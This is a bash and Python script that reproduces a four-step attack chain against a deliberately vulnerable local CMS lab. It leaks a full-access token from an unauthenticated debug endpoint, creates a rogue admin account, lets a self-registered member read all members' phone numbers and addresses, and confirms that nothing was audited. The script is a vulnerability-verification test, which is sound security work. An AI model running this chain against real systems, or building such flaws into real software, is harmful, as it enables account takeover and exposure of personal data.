#!/usr/bin/env bash
# main（脆弱性のある構成）で4つの層の欠陥が成り立つことを確かめる。
# 送り先は 127.0.0.1 のこのラボだけ（リダイレクトは追わず、環境変数のプロキシも使わない）。
# 1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-20420}"
PROJ="${LAB_COMPOSE_PROJECT:-jusnity-lab-b3-02-main}"
BASE_URL="http://127.0.0.1:${PORT}"
export BASE_URL PROJ

echo "=== [0] Waiting for ${BASE_URL}/ready (up to 40s) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c '
import json, sys
try:
    d = json.load(sys.stdin)
except ValueError:
    sys.exit(1)
sys.exit(0 if isinstance(d, dict) and d.get("service") == "jusnity-creator-cms-lab" else 1)
'; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-creator-cms-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

# 同じポートに別のプロジェクトがいないか（このプロジェクトの api が 127.0.0.1:PORT を出しているか）
published="$(docker compose -p "$PROJ" port api 8000 2>/dev/null || true)"
if [[ "$published" != "127.0.0.1:${PORT}" ]]; then
  echo "ERROR: compose project ${PROJ} does not publish api on 127.0.0.1:${PORT} (got '${published}')" >&2
  exit 1
fi

python3 - <<'PY'
import json, os, re, subprocess, sys, urllib.error, urllib.request, uuid

BASE = os.environ["BASE_URL"]
PROJ = os.environ["PROJ"]
RUN = uuid.uuid4().hex[:10]
SEED_PHONES = ["090-0000-00%d" % n for n in range(11, 17)]


def fail(msg):
    print("FAIL: " + msg, file=sys.stderr)
    sys.exit(1)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None  # 3xx は追わない（Bearer を別の送り先へ渡さない）


OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect)


def http(method, path, token=None, body=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with OPENER.open(req, timeout=10) as r:
            status, raw = r.status, r.read()
    except urllib.error.HTTPError as e:
        status, raw = e.code, e.read()
    except Exception as e:  # 接続の失敗やタイムアウトは「成立」と数えずに止める
        fail("%s %s: request error %s: %s" % (method, path, type(e).__name__, e))
    text = raw.decode("utf-8", "replace")
    try:
        obj = json.loads(text)
    except ValueError:
        obj = None
    return status, text, obj


def psql(sql):
    p = subprocess.run(
        ["docker", "compose", "-p", PROJ, "exec", "-T", "db", "psql", "-U", "postgres", "-d", "lab_cms",
         "-v", "ON_ERROR_STOP=1", "-t", "-A", "-c", sql],
        capture_output=True, text=True, timeout=60,
    )
    if p.returncode != 0:
        fail("psql failed rc=%d: %s" % (p.returncode, p.stderr.strip()[:300]))
    return p.stdout.strip()


audit_before = psql("SELECT count(*) FROM audit_events")
if not audit_before.isdigit():
    fail("unexpected audit count output: %r" % audit_before)

print("=== [1] Layer 1: debug endpoint leaks a full-access API token (stored in plain text) ===")
st, _, obj = http("GET", "/api/_debug/config")
if st != 200 or not isinstance(obj, dict):
    fail("expected GET /api/_debug/config to return 200 JSON without auth, got %s" % st)
leaked = None
for t in obj.get("api_tokens") or []:
    if isinstance(t, dict) and t.get("scope") == "full-access" and isinstance(t.get("token_value"), str):
        leaked = t["token_value"]
        break
if not leaked or not re.fullmatch(r"labtok_[0-9a-f]{16,}", leaked):
    fail("no full-access token found in the debug response")
stored = psql("SELECT count(*) FROM lab_api_tokens WHERE token_value = '%s'" % leaked)
if stored != "1":
    fail("expected the leaked token to be stored in plain text (count=%s)" % stored)
st, _, obj = http("GET", "/api/articles", leaked)
if st != 200 or not isinstance(obj, dict) or obj.get("count") != 3:
    fail("expected the leaked token to authenticate on /api/articles, got %s" % st)
print("REPRODUCED [1]: unauthenticated GET /api/_debug/config returned a working full-access token (stored in plain text).")

print("=== [2] Layer 2: the API token creates a privileged (admin) account ===")
rogue_email = "rogue-admin-%s@example.com" % RUN
rogue_pass = "Rogue-%s-pass" % RUN
st, _, obj = http("POST", "/api/admin/users", leaked,
                  {"email": rogue_email, "password": rogue_pass, "display_name": "rogue", "role": "admin"})
if st != 201 or not isinstance(obj, dict) or obj.get("role") != "admin":
    fail("expected the API token to create an admin account (201), got %s" % st)
st, _, obj = http("POST", "/api/auth/login", None, {"email": rogue_email, "password": rogue_pass})
if st != 200 or not isinstance(obj, dict) or obj.get("role") != "admin" or not obj.get("token"):
    fail("expected the created admin account to log in, got %s" % st)
rogue_session = obj["token"]
st, text, obj = http("GET", "/api/members", rogue_session)
if st != 200 or not all(p in text for p in SEED_PHONES):
    fail("expected the rogue admin to list all member profiles, got %s" % st)
print("REPRODUCED [2]: API token created admin '%s', which logged in and listed %d member profiles." % (rogue_email, obj.get("count")))

print("=== [3] Layer 3: a self-registered member can read every member profile ===")
member_email = "self-signup-%s@example.com" % RUN
member_pass = "Member-%s-pass" % RUN
st, _, obj = http("POST", "/api/auth/register", None,
                  {"email": member_email, "password": member_pass, "display_name": "self signup"})
if st != 201 or not isinstance(obj, dict) or obj.get("role") != "member":
    fail("expected self registration to succeed as member, got %s" % st)
st, _, obj = http("POST", "/api/auth/login", None, {"email": member_email, "password": member_pass})
if st != 200 or not isinstance(obj, dict) or obj.get("role") != "member":
    fail("expected the self-registered member to log in, got %s" % st)
member_session = obj["token"]
st, text, obj = http("GET", "/api/members", member_session)
if st != 200 or not isinstance(obj, dict) or obj.get("count", 0) < 6:
    fail("expected the member to list member profiles, got %s" % st)
if not all(p in text for p in SEED_PHONES) or "東京都サンプル区" not in text:
    fail("expected phone numbers and addresses of all seeded profiles in the member's response")
st, text, _ = http("GET", "/api/members/1", member_session)
if st != 200 or "090-0000-0011" not in text:
    fail("expected the member to read profile 1, got %s" % st)
print("REPRODUCED [3]: self-registered member read %d profiles (phones and addresses included)." % obj.get("count"))

print("=== [4] Layer 4: nothing above was written to audit_events ===")
audit_after = psql("SELECT count(*) FROM audit_events")
if audit_after != audit_before:
    fail("expected no new audit rows on main (before=%s, after=%s)" % (audit_before, audit_after))
print("REPRODUCED [4]: audit_events rows before=%s after=%s (token leak, admin creation and bulk reads left no record)." % (audit_before, audit_after))
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
